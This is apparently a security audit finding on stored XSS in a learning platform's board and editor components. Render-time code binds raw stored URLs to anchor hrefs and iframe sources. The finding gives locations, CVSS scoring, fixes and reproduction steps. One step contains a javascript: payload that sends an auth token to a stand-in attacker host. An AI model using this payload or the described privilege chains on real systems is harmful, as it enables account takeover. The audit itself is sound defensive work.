# VULN-036 — Boards/editor URL sinks: raw stored URLs → `<a href>` / `<iframe src>` with no render-time guard

- **Severity:** Low — three editor/board block components bind raw stored URL attributes to `href`/`iframe src` at render; the `<a href>` sink is a genuine click-`javascript:` XSS if an attribute is written via the API/collab path (bypassing the submit-time normalizer). Chains with VULN-014 / F-68 to plant at low/no privilege.
- **CVSS 3.1:** 4.0 — `AV:N/AC:H/PR:L/UI:R/S:C/C:L/I:L/A:N`
- **Confidence:** 6/10 — **NEEDS_MANUAL** (the `<a href>` click sink is reliable; the iframe sinks are browser-dependent)
- **Raw finding:** F-70
- **Category:** Stored XSS / improper URL-scheme neutralization (CWE-79)
- **Location:** `apps/web/components/Dashboard/Boards/Extensions/WebpageBlockComponent.tsx:218` (`<a href={url}>`) and `:259` (iframe `src={url}`); `apps/web/components/Dashboard/Boards/Extensions/EmbedBlockComponent.tsx:294` (iframe `src={iframeSrc}`, `:163`); `apps/web/components/Objects/Editor/Extensions/H5P/H5PBlockComponent.tsx:352` (iframe `src={h5pUrl}`, `:60`)
- **Status:** CONFIRMED (render binds raw attrs; validators are write-path-only); latent for the iframes (NEEDS_MANUAL).

## Description

Three components render URL attributes taken directly from the stored node, with URL normalization applied **only** in the submit/change handlers (the write path), never re-applied at render.

**Sink 1 — WebpageBlock anchor (the notable one).** A raw `url` node attribute is bound to `<a href>`:
```tsx
// apps/web/components/Dashboard/Boards/Extensions/WebpageBlockComponent.tsx:217-224
<a
  href={url}                      // raw node.attrs.url — click-triggered javascript: XSS
  target="_blank" rel="noopener noreferrer"
  onMouseDown={(e) => e.stopPropagation()}
  ...>
```
The same `url` is also bound to an iframe `src` (`:259`, `sandbox="allow-scripts allow-same-origin allow-forms allow-popups allow-popups-to-escape-sandbox"`). The only processing is `normalizeUrl` (`:12-17`), invoked solely from `handleUrlSubmit` (`:68`) — and it does not cleanly reject `javascript:` even there. There is **no render-time `safeHref`/scheme guard**, so a node whose `url` is set to `javascript:…` via the API/collab path renders as `<a href="javascript:…">`; a click runs script same-origin.

**Sink 2 — EmbedBlock iframe.** `iframeSrc` is the raw `embedUrl` for non-YouTube URLs (`:163`), bound at `:294` with `sandbox="allow-scripts allow-same-origin allow-forms allow-popups allow-popups-to-escape-sandbox"` (`:299`). Its `normalizeUrl` (`:26-37`) runs only in `handleUrlSubmit` (`:138`).

**Sink 3 — H5P iframe.** `h5pUrl` (`:60`) is bound at `:352` with `sandbox="allow-scripts allow-same-origin allow-popups allow-forms allow-presentation"` (`:364`). Its validator `normalizeH5PUrl` *does* hard-reject non-http(s) (`lib/media/h5pUrl.ts:129-132`) — but only in `handleSubmit` (`:303`), so an API/collab-written `h5pUrl` still reaches the iframe unchecked.

**Correction from source verification:** the iframe `sandbox` attributes are more permissive than earlier stated (all three include `allow-same-origin` **plus** `allow-forms`/`allow-popups`, and WebpageBlock adds `allow-popups-to-escape-sandbox`), and WebpageBlock has **two** sinks (anchor + iframe), not one. `allow-scripts allow-same-origin` together means a hostile framed page is *not* origin-isolated from itself, though the framed content is still a different document than LearnHouse.

## Why it's a vulnerability

All three components trust the stored node attribute at render and enforce the URL scheme only where a user types it. Board/editor documents are writable through the collab/`ydoc` path and the API, so the write-time normalizer can be bypassed. The WebpageBlock `<a href={url}>` is the reliable primitive: a `javascript:` href renders and, on click, executes in the LearnHouse origin (no `script-src` CSP — VULN-038 — and a JS-readable token → ATO-grade). This composes with **VULN-014** (board VIEWERs get WRITE) so a low-privilege viewer can plant it, and with **F-68** (hardcoded collab key on CLI installs) so an *unauthenticated* attacker can via the `ydoc` PUT.

## Reproduction steps

1. Obtain write access to a board's Yjs doc — as a board editor, or (chaining VULN-014) as any board VIEWER, or (chaining F-68 on CLI installs) unauthenticated via the `ydoc` PUT.
2. Insert a Webpage block whose `url` node attribute is `javascript:fetch('/api/auth/refresh',{credentials:'include'}).then(r=>r.json()).then(j=>new Image().src='https://evil.example/t?d='+encodeURIComponent(JSON.stringify(j)))`.
3. Any user who opens the board and clicks the block's external-link anchor runs the script as themselves in the LearnHouse origin → token exfiltration.
4. (Manual, stage 10) For sinks 2/3, test whether the target browsers execute a non-http(s) iframe `src` under the given `sandbox`.

## Impact & CVSS 3.1

The `<a href>` sink is a click-triggered same-origin XSS (ATO-grade given VULN-038 + JS-readable token) plantable at viewer/unauth privilege via the chains; the iframe sinks are browser-dependent. **CVSS 4.0 (`AV:N/AC:H/PR:L/UI:R/S:C/C:L/I:L/A:N`)** — AC:H/UI:R (must write the attr + get a click), scope change into the viewer's session.

## Prerequisites

- Write access to a board/editor doc: board/course editor directly, or any board VIEWER via VULN-014, or unauthenticated via F-68 on CLI-provisioned installs. Viewer must click (for the anchor sink). No flag.

## Suggested fix

Apply `safeHref()` at **render** to `WebpageBlockComponent`'s anchor; validate the iframe `src` scheme at render in all three components; reject non-http(s) URLs server-side on board/block write; and drop `allow-same-origin` from the board iframes' `sandbox`.
